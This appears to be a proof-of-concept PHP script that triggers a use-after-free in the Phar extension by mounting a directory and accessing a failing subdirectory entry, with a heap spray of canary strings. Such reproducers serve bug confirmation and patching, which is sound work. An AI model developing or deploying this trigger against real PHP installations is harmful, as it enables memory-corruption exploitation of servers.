<?php
$canary = hex2bin(getenv('RECLAIM_CANARY'));
$canary_len = strlen($canary);

$phar = __DIR__ . '/base.phar';
@unlink($phar);
$p = new Phar($phar);
$p->addFromString('x.txt', 'x');
$p->setStub('<?php __HALT_COMPILER(); ?>');
unset($p);

@mkdir(__DIR__ . '/mnt/s2', 0777, true);

// Pre-spray bin-32 slots (zend_string with 7-byte val = 32 bytes total)
// with canary content, hoping one gets reused by spprintf's erealloc.
// In practice, the freed test pointer (bin-32) is not reclaimed between
// efree(test) and strlen(test) since they're in the same C function.
$spray = [];
$pad = str_pad($canary, 7, "\x00");
for ($i = 0; $i < 500; $i++) {
    $spray[] = substr($pad, 0, 7) . chr($i & 0xff);
}

$p = new Phar($phar);
Phar::mount('phar://' . $phar . '/m', __DIR__ . '/mnt');

// Trigger the UAF: access a mounted subdir that causes phar_mount_entry to fail
try {
    $p['m/s2/'];
} catch (\Throwable $e) {}

exit(0);
